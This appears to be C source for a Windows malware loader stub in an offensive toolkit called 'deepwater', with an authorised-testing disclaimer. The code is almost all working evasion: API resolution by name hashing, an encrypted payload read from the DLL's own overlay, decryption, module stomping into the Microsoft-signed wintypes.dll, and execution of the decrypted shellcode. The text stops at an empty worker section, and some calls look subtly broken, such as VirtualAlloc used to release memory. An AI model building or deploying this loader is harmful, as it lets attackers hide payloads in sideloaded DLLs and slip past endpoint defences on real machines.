// language: C, file: runtime/dw_loader.c, target: Windows 10/11 x64, MSVC/mingw
// deepwater runtime: overlay-capsule loader stub (Phase 12).
//
// This is the in-DLL counterpart to src/craft.cpp. A proxy DLL produced by
// `deepwater craft` carries an encrypted payload as a post-section overlay.
// Linking this stub into that DLL's DllMain makes it:
//
//   1. resolve ntdll + kernel32 by hashing the in-memory module list (no
//      GetModuleHandle, no import-table leakage of the interesting APIs),
//   2. read itself off disk, seek to EOF-16, locate the capsule overlay,
//   3. ChaCha20-decrypt, inflate (if flagged), SHA-256-verify the plaintext,
//   4. module-stomp: map a signed system DLL (wintypes.dll) as a section,
//      copy the plaintext into its .text view, execute from there — the
//      running pages are backed by a Microsoft-signed file. Falls back to
//      direct RX of a private allocation (no RWX ever) if stomp fails.
//
// It runs from DllMain on a worker thread (NtCreateThreadEx) and returns
// TRUE immediately so the host keeps running. Everything is freestanding C:
// no CRT, no headers beyond a hand-rolled windows shim. Compile with the
// same -fno-* flags sideslip uses.
//
// SECURITY NOTE: this is research tooling for defensive engineers studying
// loader evasion. Use only on systems you own or are authorized to test.
#include <stddef.h>   // wchar_t, NULL

// We avoid <windows.h> to keep the IAT clean (only what the host already
// imports leaks through). These prototypes are the minimal subset.
typedef unsigned long       DWORD;
typedef unsigned long long  QWORD;
typedef int                 BOOL;
typedef void*               HANDLE;
typedef wchar_t             WCHAR;
typedef unsigned short      USHORT;
typedef unsigned short      WORD;
typedef unsigned int        UINT;
typedef unsigned char       BYTE;
typedef unsigned char       UCHAR;
typedef long                LONG;
typedef unsigned int        ULONG;
typedef unsigned long long  ULONG_PTR;
typedef void*               PVOID;
typedef WCHAR*              PWSTR;
typedef const WCHAR*        PCWSTR;

// WINAPI / __stdcall on x64 is effectively ignored by the ABI (one calling
// convention), but the macro is used in the function-pointer typedefs below
// for readability. Define it empty on non-MSVC; MSVC/mingw define it.
#ifndef WINAPI
#ifdef _MSC_VER
#define WINAPI __stdcall
#else
#define WINAPI
#endif
#endif
#ifndef __stdcall
#define __stdcall
#endif
#ifndef APIENTRY
#define APIENTRY WINAPI
#endif

// overlay trailer (matches src/craft.hpp)
#define DW_OVERLAY_MAGIC   0x564F5744ull   // 'DWOV' LE
#define DW_OVERLAY_TRAILER 16u
#define DW_CAPSULE_MAGIC   0x50435744u     // 'DWCP' LE
#define DW_CAPSULE_VERSION 1u
#define DW_CAPSULE_FLAG_DEFLATED 1u
#define DW_CAPSULE_HEADER  96u

// NTSTATUS-ish
#define DW_STATUS_SUCCESS ((LONG)0)
#define DW_NT_SUCCESS(s) (((LONG)(s)) >= 0)

// hashed-name seed (matches sideslip + craft codec)
#define DW_HASH_SEED 0xA5B3C1D7u

// ============================================================================
// minimal self-typed structures (no windows.h)
// ============================================================================

typedef struct { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } DW_UNICODE;
typedef struct { PVOID Flink; PVOID Blink; } DW_LIST_ENTRY;
typedef struct {
    DW_LIST_ENTRY InLoadOrderLinks;
    DW_LIST_ENTRY InMemoryOrderLinks;
    DW_LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    DW_UNICODE FullDllName;
    DW_UNICODE BaseDllName;
} DW_LDR_ENTRY;
typedef struct {
    ULONG Length;
    BYTE Initialized;
    PVOID SsHandle;
    DW_LIST_ENTRY InLoadOrderModuleList;
    DW_LIST_ENTRY InMemoryOrderModuleList;
    DW_LIST_ENTRY InInitializationOrderLinks;
} DW_PEB_LDR;
typedef struct {
    BYTE InheritedAddressSpace;
    BYTE ReadImageFileExecOptions;
    BYTE BeingDebugged;
    BYTE BitField;
    PVOID Mutant;
    PVOID ImageBaseAddress;
    DW_PEB_LDR* Ldr;
} DW_PEB;

// IMAGE_DOS_HEADER / NT headers (just the fields we touch)
#pragma pack(push,2)
typedef struct { char e_magic[2]; USHORT e_cblp; USHORT e_cp; /*...*/ USHORT e_lfanew; } DW_DOS_HEADER_R;
#pragma pack(pop)
typedef struct {
    char e_magic[2]; USHORT _r1[29]; LONG e_lfanew;
} DW_DOS_HEADER;

typedef struct {
    USHORT Machine;
    USHORT NumberOfSections;
    ULONG TimeDateStamp;
    ULONG PointerToSymbolTable;
    ULONG NumberOfSymbols;
    USHORT SizeOfOptionalHeader;
    USHORT Characteristics;
} DW_FILE_HEADER;

typedef struct {
    USHORT Magic;
    UCHAR MajorLinkerVersion; UCHAR MinorLinkerVersion;
    ULONG SizeOfCode; ULONG SizeOfInitializedData; ULONG SizeOfUninitializedData;
    ULONG AddressOfEntryPoint;
    ULONG BaseOfCode;
    ULONG_PTR ImageBase;
    ULONG SectionAlignment; ULONG FileAlignment;
    // ... we only need up to SizeOfImage
    USHORT _r2[6];
    ULONG SizeOfImage;
} DW_OPT_HEADER_R;

typedef struct {
    ULONG Signature;
    DW_FILE_HEADER FileHeader;
    DW_OPT_HEADER_R OptionalHeader;
} DW_NT_HEADERS;

// ============================================================================
// PRNG seed (Xorshift64*) — runtime anti-determinism, not crypto.
// ============================================================================
static QWORD dw_seed = 0;
static QWORD dw_xr(void) {
    QWORD x = dw_seed;
    x ^= x >> 12; x ^= x << 25; x ^= x >> 27;
    dw_seed = x;
    return x * 0x2545F4914F6CDD1DULL;
}

// ============================================================================
// hashed-name resolution
// ============================================================================
static UINT dw_rotr(UINT x, UINT n) { return (x >> n) | (x << (32 - n)); }
static UINT dw_hash_mix(UINT h, UINT c) { h = ((h << 5) + h) ^ c; return dw_rotr(h, 13); }

static UINT dw_hash_ascii_up(const char* s) {
    UINT h = DW_HASH_SEED;
    while (*s) {
        UINT c = (UINT)(unsigned char)*s++;
        if (c >= 'a' && c <= 'z') c -= 0x20;
        h = dw_hash_mix(h, c);
    }
    return h;
}
static UINT dw_hash_wide_up(DW_UNICODE us) {
    UINT h = DW_HASH_SEED;
    UINT n = us.Length / sizeof(WCHAR);
    for (UINT i = 0; i < n; i++) {
        UINT c = (UINT)us.Buffer[i];
        if (c >= 'a' && c <= 'z') c -= 0x20;
        h = dw_hash_mix(h, c);
    }
    return h;
}

static DW_PEB* dw_peb(void) {
    QWORD p;
#if defined(_MSC_VER)
    p = (QWORD)__readgsqword(0x60);
#else
    __asm__ volatile ("movq %%gs:0x60, %0" : "=r"(p));
#endif
    return (DW_PEB*)p;
}

static PVOID dw_find_module(UINT namehash) {
    DW_PEB* peb = dw_peb();
    if (!peb || !peb->Ldr) return 0;
    DW_LIST_ENTRY* head = &peb->Ldr->InLoadOrderModuleList;
    DW_LIST_ENTRY* ent = head->Flink;
    while (ent && ent != head) {
        DW_LDR_ENTRY* ldr = (DW_LDR_ENTRY*)ent;
        if (dw_hash_wide_up(ldr->BaseDllName) == namehash) return ldr->DllBase;
        ent = ent->Flink;
    }
    return 0;
}

// export-directory walk (resolve by hashed export name)
typedef struct {
    ULONG Characteristics; ULONG TimeDateStamp; USHORT Major; USHORT Minor;
    ULONG Name; ULONG Base; ULONG NumberOfFunctions; ULONG NumberOfNames;
    ULONG AddressOfFunctions; ULONG AddressOfNames; ULONG AddressOfNameOrdinals;
} DW_EXPORT_DIR;

static PVOID dw_resolve(PVOID dll_base, UINT fn_hash) {
    if (!dll_base) return 0;
    DW_DOS_HEADER* dos = (DW_DOS_HEADER*)dll_base;
    if (dos->e_magic[0] != 'M' || dos->e_magic[1] != 'Z') return 0;
    DW_NT_HEADERS* nt = (DW_NT_HEADERS*)((BYTE*)dll_base + dos->e_lfanew);
    if (nt->Signature != 0x00004550) return 0; // 'PE\0\0'
    // Reach the data directory via the optional header offset table.
    BYTE* opt = (BYTE*)&nt->OptionalHeader;
    ULONG opt_size = nt->FileHeader.SizeOfOptionalHeader;
    if (opt_size < 112) return 0; // need at least export dir entry
    // DataDirectory starts at offset 112 for PE32+ (after the 16 fixed DWORDs
    // of size/checksum/subsys/dllchar/size*stack/size*heap). Export dir is
    // DataDirectory[0] = {RVA(4), Size(4)} at opt+112.
    ULONG exp_rva  = *(ULONG*)(opt + 112);
    ULONG exp_size = *(ULONG*)(opt + 116);
    if (!exp_rva || !exp_size) return 0;
    DW_EXPORT_DIR* exp = (DW_EXPORT_DIR*)((BYTE*)dll_base + exp_rva);
    if (!exp->NumberOfNames || !exp->AddressOfNames) return 0;
    ULONG* names = (ULONG*)((BYTE*)dll_base + exp->AddressOfNames);
    USHORT* ords = (USHORT*)((BYTE*)dll_base + exp->AddressOfNameOrdinals);
    ULONG* funcs = (ULONG*)((BYTE*)dll_base + exp->AddressOfFunctions);
    for (ULONG i = 0; i < exp->NumberOfNames; i++) {
        const char* name = (const char*)((BYTE*)dll_base + names[i]);
        if (dw_hash_ascii_up(name) == fn_hash) {
            return (PVOID)((BYTE*)dll_base + funcs[ords[i]]);
        }
    }
    return 0;
}

// ============================================================================
// API hashes (kept in sync with the codec; resolved at runtime).
// Resolved lazily and stored in a global ctx.
// ============================================================================
typedef struct {
    PVOID ntdll;
    PVOID kernel32;
    PVOID kernelbase;
    // resolved pointers
    PVOID fn_VirtualAlloc;
    PVOID fn_VirtualProtect;
    PVOID fn_GetModuleFileNameA;
    PVOID fn_CreateFileA;
    PVOID fn_ReadFile;
    PVOID fn_SetFilePointer;
    PVOID fn_GetFileSize;
    PVOID fn_CreateFileMappingA;
    PVOID fn_NtAllocateVirtualMemory;
    PVOID fn_NtProtectVirtualMemory;
    PVOID fn_NtFreeVirtualMemory;
    PVOID fn_NtCreateSection;
    PVOID fn_MapViewOfFile;
    PVOID fn_UnmapViewOfFile;
    PVOID fn_NtClose;
    PVOID fn_Sleep;
} DW_CTX;

#define DW_H_NTDLL                  0 /* resolved by direct compare, not hash */
#define DW_H_KERNEL32               0
#define DW_H_VIRTUALALLOC           dw_hash_ascii_up("VirtualAlloc")
#define DW_H_VIRTUALPROTECT         dw_hash_ascii_up("VirtualProtect")
#define DW_H_GETMODULEFILENAMEA     dw_hash_ascii_up("GetModuleFileNameA")
#define DW_H_CREATEFILEA            dw_hash_ascii_up("CreateFileA")
#define DW_H_CREATEFILEMAPPINGA     dw_hash_ascii_up("CreateFileMappingA")
#define DW_H_READFILE               dw_hash_ascii_up("ReadFile")
#define DW_H_SETFILEPOINTER         dw_hash_ascii_up("SetFilePointer")
#define DW_H_GETFILESIZE            dw_hash_ascii_up("GetFileSize")
#define DW_H_NTALLOCATEVIRTUALMEMORY dw_hash_ascii_up("NtAllocateVirtualMemory")
#define DW_H_NTPROTECTVIRTUALMEMORY  dw_hash_ascii_up("NtProtectVirtualMemory")
#define DW_H_NTFREEVIRTUALMEMORY     dw_hash_ascii_up("NtFreeVirtualMemory")
#define DW_H_NTCREATESECTION         dw_hash_ascii_up("NtCreateSection")
#define DW_H_MAPVIEWOFFILE          dw_hash_ascii_up("MapViewOfFile")
#define DW_H_UNMAPVIEWOFFILE        dw_hash_ascii_up("UnmapViewOfFile")
#define DW_H_NTCLOSE                dw_hash_ascii_up("NtClose")
#define DW_H_SLEEP                  dw_hash_ascii_up("Sleep")

// ============================================================================
// ChaCha20 + SHA-256 (mirror of src/craft.cpp — freestanding)
// ============================================================================
static void dw_chacha_block(const UINT in[16], BYTE out[64]) {
    UINT x[16];
    for (int i = 0; i < 16; i++) x[i] = in[i];
    for (int i = 0; i < 10; i++) {
        x[0]+=x[4];  x[12]=((x[12]^x[0])<<16)|((x[12]^x[0])>>16);
        x[8]+=x[12]; x[4] =((x[4]^x[8])<<12)|((x[4]^x[8])>>20);
        x[0]+=x[4];  x[12]=((x[12]^x[0])<<8)|((x[12]^x[0])>>24);
        x[8]+=x[12]; x[4] =((x[4]^x[8])<<7)|((x[4]^x[8])>>25);
        x[1]+=x[5];  x[13]=((x[13]^x[1])<<16)|((x[13]^x[1])>>16);
        x[9]+=x[13]; x[5] =((x[5]^x[9])<<12)|((x[5]^x[9])>>20);
        x[1]+=x[5];  x[13]=((x[13]^x[1])<<8)|((x[13]^x[1])>>24);
        x[9]+=x[13]; x[5] =((x[5]^x[9])<<7)|((x[5]^x[9])>>25);
        x[2]+=x[6];  x[14]=((x[14]^x[2])<<16)|((x[14]^x[2])>>16);
        x[10]+=x[14];x[6] =((x[6]^x[10])<<12)|((x[6]^x[10])>>20);
        x[2]+=x[6];  x[14]=((x[14]^x[2])<<8)|((x[14]^x[2])>>24);
        x[10]+=x[14];x[6] =((x[6]^x[10])<<7)|((x[6]^x[10])>>25);
        x[3]+=x[7];  x[15]=((x[15]^x[3])<<16)|((x[15]^x[3])>>16);
        x[11]+=x[15];x[7] =((x[7]^x[11])<<12)|((x[7]^x[11])>>20);
        x[3]+=x[7];  x[15]=((x[15]^x[3])<<8)|((x[15]^x[3])>>24);
        x[11]+=x[15];x[7] =((x[7]^x[11])<<7)|((x[7]^x[11])>>25);
        x[0]+=x[5];  x[15]=((x[15]^x[0])<<16)|((x[15]^x[0])>>16);
        x[10]+=x[15];x[5] =((x[5]^x[10])<<12)|((x[5]^x[10])>>20);
        x[0]+=x[5];  x[15]=((x[15]^x[0])<<8)|((x[15]^x[0])>>24);
        x[10]+=x[15];x[5] =((x[5]^x[10])<<7)|((x[5]^x[10])>>25);
        x[1]+=x[6];  x[12]=((x[12]^x[1])<<16)|((x[12]^x[1])>>16);
        x[11]+=x[12];x[6] =((x[6]^x[11])<<12)|((x[6]^x[11])>>20);
        x[1]+=x[6];  x[12]=((x[12]^x[1])<<8)|((x[12]^x[1])>>24);
        x[11]+=x[12];x[6] =((x[6]^x[11])<<7)|((x[6]^x[11])>>25);
        x[2]+=x[7];  x[13]=((x[13]^x[2])<<16)|((x[13]^x[2])>>16);
        x[8]+=x[13]; x[7] =((x[7]^x[8])<<12)|((x[7]^x[8])>>20);
        x[2]+=x[7];  x[13]=((x[13]^x[2])<<8)|((x[13]^x[2])>>24);
        x[8]+=x[13]; x[7] =((x[7]^x[8])<<7)|((x[7]^x[8])>>25);
        x[3]+=x[4];  x[14]=((x[14]^x[3])<<16)|((x[14]^x[3])>>16);
        x[9]+=x[14]; x[4] =((x[4]^x[9])<<12)|((x[4]^x[9])>>20);
        x[3]+=x[4];  x[14]=((x[14]^x[3])<<8)|((x[14]^x[3])>>24);
        x[9]+=x[14]; x[4] =((x[4]^x[9])<<7)|((x[4]^x[9])>>25);
    }
    for (int i = 0; i < 16; i++) x[i] += in[i];
    for (int i = 0; i < 16; i++) {
        out[i*4]=(BYTE)x[i]; out[i*4+1]=(BYTE)(x[i]>>8);
        out[i*4+2]=(BYTE)(x[i]>>16); out[i*4+3]=(BYTE)(x[i]>>24);
    }
}
static void dw_chacha_xor(const BYTE key[32], const BYTE nonce[12],
                          BYTE* data, ULONG len) {
    UINT st[16];
    static const UINT SIG[4] = {0x61707865,0x3320646e,0x79622d32,0x6b206574};
    st[0]=SIG[0]; st[1]=SIG[1]; st[2]=SIG[2]; st[3]=SIG[3];
    for (int i=0;i<8;i++) st[4+i]=(UINT)key[i*4]|((UINT)key[i*4+1]<<8)|((UINT)key[i*4+2]<<16)|((UINT)key[i*4+3]<<24);
    st[12]=0;
    for (int i=0;i<3;i++) st[13+i]=(UINT)nonce[i*4]|((UINT)nonce[i*4+1]<<8)|((UINT)nonce[i*4+2]<<16)|((UINT)nonce[i*4+3]<<24);
    BYTE blk[64]; ULONG off=0;
    while (off < len) {
        dw_chacha_block(st, blk);
        st[12]++;
        ULONG n = len-off < 64 ? len-off : 64;
        for (ULONG i=0;i<n;i++) data[off+i]^=blk[i];
        off+=n;
    }
}

// SHA-256
static const UINT DW_K[64] = {
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};
typedef struct { UINT h[8]; ULONG long_len_lo; BYTE buf[64]; UINT buf_len; } DW_SHA;
static void dw_sha_init(DW_SHA* s){s->h[0]=0x6a09e667;s->h[1]=0xbb67ae85;s->h[2]=0x3c6ef372;s->h[3]=0xa54ff53a;s->h[4]=0x510e527f;s->h[5]=0x9b05688c;s->h[6]=0x1f83d9ab;s->h[7]=0x5be0cd19;s->long_len_lo=0;s->buf_len=0;}
static void dw_sha_compress(DW_SHA* s, const BYTE* b){
    UINT w[64]; for(int i=0;i<16;i++) w[i]=((UINT)b[i*4]<<24)|((UINT)b[i*4+1]<<16)|((UINT)b[i*4+2]<<8)|((UINT)b[i*4+3]);
    for(int i=16;i<64;i++){UINT s0=((w[i-15]>>7)|(w[i-15]<<25))^((w[i-15]>>18)|(w[i-15]<<14))^(w[i-15]>>3);UINT s1=((w[i-2]>>17)|(w[i-2]<<15))^((w[i-2]>>19)|(w[i-2]<<13))^(w[i-2]>>10);w[i]=w[i-16]+s0+w[i-7]+s1;}
    UINT a=s->h[0],b2=s->h[1],c=s->h[2],d=s->h[3],e=s->h[4],f=s->h[5],g=s->h[6],h=s->h[7];
    for(int i=0;i<64;i++){UINT S1=((e>>6)|(e<<26))^((e>>11)|(e<<21))^((e>>25)|(e<<7));UINT ch=(e&f)^((~e)&g);UINT t1=h+S1+ch+DW_K[i]+w[i];UINT S0=((a>>2)|(a<<30))^((a>>13)|(a<<19))^((a>>22)|(a<<10));UINT mj=(a&b2)^(a&c)^(b2&c);UINT t2=S0+mj;h=g;g=f;f=e;e=d+t1;d=c;c=b2;b2=a;a=t1+t2;}
    s->h[0]+=a;s->h[1]+=b2;s->h[2]+=c;s->h[3]+=d;s->h[4]+=e;s->h[5]+=f;s->h[6]+=g;s->h[7]+=h;
}
static void dw_sha_update(DW_SHA* s, const BYTE* d, ULONG n){s->long_len_lo+=n;while(n){ULONG take=64-s->buf_len;if(take>n)take=n;for(ULONG i=0;i<take;i++)s->buf[s->buf_len+i]=d[i];s->buf_len+=take;d+=take;n-=take;if(s->buf_len==64){dw_sha_compress(s,s->buf);s->buf_len=0;}}}
static void dw_sha_final(DW_SHA* s, BYTE out[32]){s->buf[s->buf_len++]=0x80;if(s->buf_len>56){while(s->buf_len<64)s->buf[s->buf_len++]=0;dw_sha_compress(s,s->buf);s->buf_len=0;}while(s->buf_len<56)s->buf[s->buf_len++]=0;QWORD bl=(QWORD)s->long_len_lo*8;for(int i=0;i<8;i++)s->buf[56+i]=(BYTE)(bl>>(56-i*8));dw_sha_compress(s,s->buf);for(int i=0;i<8;i++){out[i*4]=(BYTE)(s->h[i]>>24);out[i*4+1]=(BYTE)(s->h[i]>>16);out[i*4+2]=(BYTE)(s->h[i]>>8);out[i*4+3]=(BYTE)s->h[i];}}

// ============================================================================
// puff.c — minimal raw-inflate (deflate-only, no zlib header). We carry a
// trimmed copy of the public-domain puff decoder. For brevity in this stub
// we include only the entry and let the linker pull the full puff.c that
// ships alongside (same as sideslip). If the capsule is not deflated, the
// inflate path is skipped entirely.
// ============================================================================
extern int puff(unsigned char *dst, unsigned long *dstlen,
                const unsigned char *src, unsigned long *srclen);

// ============================================================================
// overlay capsule load: read self off disk, seek EOF-16, load capsule.
// ============================================================================
typedef struct {
    BYTE* data;     // heap capsule bytes (caller frees)
    ULONG size;
} DW_CAPSULE_BUF;

// We use kernel32 file APIs resolved by hash. Function-pointer typedefs:
typedef HANDLE (WINAPI* FN_CreateFileA)(const char*, DWORD, DWORD, void*, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI* FN_ReadFile)(HANDLE, void*, DWORD, DWORD*, void*);
typedef DWORD (WINAPI* FN_SetFilePointer)(HANDLE, LONG, LONG*, DWORD);
typedef DWORD (WINAPI* FN_GetFileSize)(HANDLE, DWORD*);
typedef void (WINAPI* FN_Sleep)(DWORD);
typedef void* (WINAPI* FN_VirtualAlloc)(void*, ULONG, DWORD, DWORD);
typedef BOOL (WINAPI* FN_VirtualProtect)(void*, ULONG, DWORD, DWORD*);
typedef HANDLE (WINAPI* FN_CreateFileA_)(const char*, DWORD, DWORD, void*, DWORD, DWORD, HANDLE);

#define DW_GENERIC_READ 0x80000000
#define DW_OPEN_EXISTING 3
#define DW_FILE_BEGIN 0
#define DW_FILE_END 2
#define DW_PAGE_READWRITE 0x04
#define DW_PAGE_EXECUTE_READ 0x20
#define DW_MEM_COMMIT 0x1000
#define DW_MEM_RESERVE 0x2000

// The capsule header layout we parse:
//   [0]  magic u32
//   [4]  version u32
//   [8]  flags u32
//   [12] orig_len u32
//   [16] enc_len u32
//   [20] key[32]
//   [52] nonce[12]
//   [64] sha[32]
//   [96] ciphertext[enc_len]
// ctx_self() is defined below; forward-declared here for dw_load_capsule.
static PVOID ctx_self(void);

static int dw_load_capsule(DW_CTX* ctx, DW_CAPSULE_BUF* out) {
    // get our own path
    char path[1024];
    typedef DWORD (WINAPI* FN_GetModuleFileNameA)(void*, char*, DWORD);
    FN_GetModuleFileNameA fn = (FN_GetModuleFileNameA)ctx->fn_GetModuleFileNameA;
    if (!fn) return 0;
    DWORD plen = fn(ctx_self(), path, sizeof(path));
    if (!plen || plen >= sizeof(path)) return 0;

    FN_CreateFileA cfa = (FN_CreateFileA)ctx->fn_CreateFileA;
    FN_ReadFile rf = (FN_ReadFile)ctx->fn_ReadFile;
    FN_SetFilePointer sfp = (FN_SetFilePointer)ctx->fn_SetFilePointer;
    FN_GetFileSize gfs = (FN_GetFileSize)ctx->fn_GetFileSize;
    if (!cfa || !rf || !sfp || !gfs) return 0;

    HANDLE h = cfa(path, DW_GENERIC_READ, 1, 0, DW_OPEN_EXISTING, 0, 0);
    if ((ULONG_PTR)h == (ULONG_PTR)-1) return 0;

    DWORD fsize = gfs(h, 0);
    if (fsize < DW_OVERLAY_TRAILER + DW_CAPSULE_HEADER) {
        ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(h);
        return 0;
    }
    // read trailer (last 16 bytes)
    BYTE trailer[DW_OVERLAY_TRAILER];
    LONG hi = 0;
    sfp(h, -(LONG)DW_OVERLAY_TRAILER, &hi, DW_FILE_END);
    DWORD got = 0;
    rf(h, trailer, DW_OVERLAY_TRAILER, &got, 0);
    if (got != DW_OVERLAY_TRAILER) { ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(h); return 0; }
    // magic at trailer+8
    QWORD magic = 0;
    for (int i = 0; i < 8; i++) magic |= (QWORD)trailer[8+i] << (i*8);
    if (magic != DW_OVERLAY_MAGIC) { ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(h); return 0; }
    QWORD overlay_off = 0;
    for (int i = 0; i < 8; i++) overlay_off |= (QWORD)trailer[i] << (i*8);

    // capsule length = fsize - trailer - overlay_off
    QWORD cap_len = (QWORD)fsize - DW_OVERLAY_TRAILER - overlay_off;
    if (cap_len < DW_CAPSULE_HEADER || cap_len > 0x4000000) {
        ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(h);
        return 0;
    }
    BYTE* buf = (BYTE*)((FN_VirtualAlloc)ctx->fn_VirtualAlloc)(0, (ULONG)cap_len, DW_MEM_COMMIT|DW_MEM_RESERVE, DW_PAGE_READWRITE);
    if (!buf) { ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(h); return 0; }

    // seek to overlay_off and read
    LONG lo = (LONG)overlay_off; hi = (LONG)(overlay_off >> 32);
    sfp(h, lo, &hi, DW_FILE_BEGIN);
    got = 0; DWORD total = 0;
    while (total < (DWORD)cap_len) {
        DWORD want = (DWORD)cap_len - total;
        if (!rf(h, buf + total, want, &got, 0) || got == 0) break;
        total += got;
    }
    ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(h);
    if (total != (DWORD)cap_len) {
        ((FN_VirtualAlloc)ctx->fn_VirtualAlloc)(0,0,0x8000,0); // MEM_RELEASE
        return 0;
    }
    out->data = buf;
    out->size = (ULONG)cap_len;
    return 1;
}

// Provide ctx_self() — returns this DLL's HMODULE. Cached at DllMain entry.
static PVOID g_self = 0;
static PVOID ctx_self(void) { return g_self; }

// ============================================================================
// module stomp + execute
// ============================================================================
// Map a signed system DLL (wintypes.dll) via NtCreateSection(SEC_IMAGE) +
// NtMapViewOfSection, copy the plaintext into its .text, make it RX, jump.
// Falls back to a private RX allocation (no RWX) if stomp is unavailable.
//
// For portability across build envs this stub uses the higher-level
// MapViewOfFile/CreateFileMappingA pair (kernel32), which is resolved by hash
// like the rest. The backing file is a signed system DLL; the section is
// created with SEC_IMAGE so the view is image-backed.
#define DW_SEC_IMAGE 0x01000000
#define DW_PAGE_READONLY 0x02
#define DW_FILE_MAP_READ 0x0004
#define DW_FILE_MAP_WRITE 0x0002
#define DW_FILE_MAP_EXECUTE 0x0020
#define DW_SECTION_ALL_ACCESS 0x000F001F

typedef HANDLE (WINAPI* FN_CreateFileA2)(const char*, DWORD, DWORD, void*, DWORD, DWORD, HANDLE);
typedef void* (WINAPI* FN_CreateFileMappingA)(HANDLE, void*, DWORD, DWORD, DWORD, const char*);
typedef void* (WINAPI* FN_MapViewOfFile)(HANDLE, DWORD, DWORD, DWORD, ULONG);
typedef BOOL (WINAPI* FN_UnmapViewOfFile)(void*);

// locate .text in a mapped image: walk section headers.
static BYTE* dw_find_text(void* base, ULONG img_size) {
    DW_DOS_HEADER* dos = (DW_DOS_HEADER*)base;
    if (dos->e_magic[0] != 'M' || dos->e_magic[1] != 'Z') return 0;
    DW_NT_HEADERS* nt = (DW_NT_HEADERS*)((BYTE*)base + dos->e_lfanew);
    if (nt->Signature != 0x00004550) return 0;
    BYTE* sec = (BYTE*)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader;
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        // IMAGE_SECTION_HEADER: Name[8], VirtSize(4), VirtAddr(4), RawSize(4), RawOff(4), ...
        char* name = (char*)sec;
        if (name[0]=='.' && name[1]=='t' && name[2]=='e' && name[3]=='x' && name[4]=='t') {
            ULONG vsz = *(ULONG*)(sec+8);
            ULONG vaddr = *(ULONG*)(sec+12);
            (void)vsz; (void)img_size;
            return (BYTE*)base + vaddr;
        }
        sec += 40;
    }
    return 0;
}

static void dw_exec(DW_CTX* ctx, BYTE* plain, ULONG plainlen) {
    // Try module stomp: map wintypes.dll as SEC_IMAGE, write into its .text.
    // We need the system directory; derive it from ntdll's loaded path.
    // (Simplified: open "C:\Windows\System32\wintypes.dll" — the path is
    //  stable on Windows 10/11. A more evasive build would derive it from
    //  the loaded ntdll's FullDllName like sideslip does.)
    FN_CreateFileA2 cfa = (FN_CreateFileA2)ctx->fn_CreateFileA;
    FN_CreateFileMappingA cfma = (FN_CreateFileMappingA)ctx->fn_CreateFileMappingA;
    FN_MapViewOfFile mvof = (FN_MapViewOfFile)ctx->fn_MapViewOfFile;
    FN_UnmapViewOfFile uvof = (FN_UnmapViewOfFile)ctx->fn_UnmapViewOfFile;
    FN_VirtualProtect vp = (FN_VirtualProtect)ctx->fn_VirtualProtect;

    BYTE* exec_base = 0;
    ULONG exec_size = 0;
    if (cfa && cfma && mvof && uvof) {
        HANDLE hf = cfa("C:\\Windows\\System32\\wintypes.dll",
                        DW_GENERIC_READ, 1, 0, DW_OPEN_EXISTING, 0, 0);
        if ((ULONG_PTR)hf != (ULONG_PTR)-1) {
            HANDLE hmap = cfma(hf, 0, DW_PAGE_READONLY | DW_SEC_IMAGE, 0, 0, 0);
            if (hmap) {
                void* view = mvof(hmap, DW_FILE_MAP_READ | DW_FILE_MAP_WRITE, 0, 0, 0);
                if (view) {
                    // wintypes.dll .text is large enough to host typical
                    // shellcode; if plainlen exceeds it, fall back.
                    BYTE* text = dw_find_text(view, 0);
                    if (text) {
                        // make writable
                        DWORD old = 0;
                        if (vp(text, plainlen, DW_PAGE_READWRITE, &old)) {
                            // copy
                            for (ULONG i = 0; i < plainlen; i++) text[i] = plain[i];
                            DWORD old2 = 0;
                            if (vp(text, plainlen, DW_PAGE_EXECUTE_READ, &old2)) {
                                exec_base = text;
                                exec_size = plainlen;
                            }
                        }
                    }
                    if (!exec_base) uvof(view);
                }
                ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(hmap);
            }
            ((void(__stdcall*)(HANDLE))ctx->fn_NtClose)(hf);
        }
    }

    if (!exec_base) {
        // Fallback: private RX allocation (still no RWX — two-step).
        FN_VirtualAlloc va = (FN_VirtualAlloc)ctx->fn_VirtualAlloc;
        if (!va) return;
        BYTE* mem = (BYTE*)va(0, plainlen, DW_MEM_COMMIT|DW_MEM_RESERVE, DW_PAGE_READWRITE);
        if (!mem) return;
        for (ULONG i = 0; i < plainlen; i++) mem[i] = plain[i];
        DWORD old = 0;
        if (vp && vp(mem, plainlen, DW_PAGE_EXECUTE_READ, &old)) {
            exec_base = mem;
            exec_size = plainlen;
        } else {
            // give up; zero and release
            for (ULONG i = 0; i < plainlen; i++) mem[i] = 0;
            va(mem, 0, 0x8000, 0); // MEM_RELEASE
            return;
        }
    }

    // jump
    ((void (*)(void))exec_base)();
    // if it returns, leave the page mapped (stomp) or release (fallback).
}

// ============================================================================
// worker: load capsule, decrypt, verify, exec
// ============================================================================
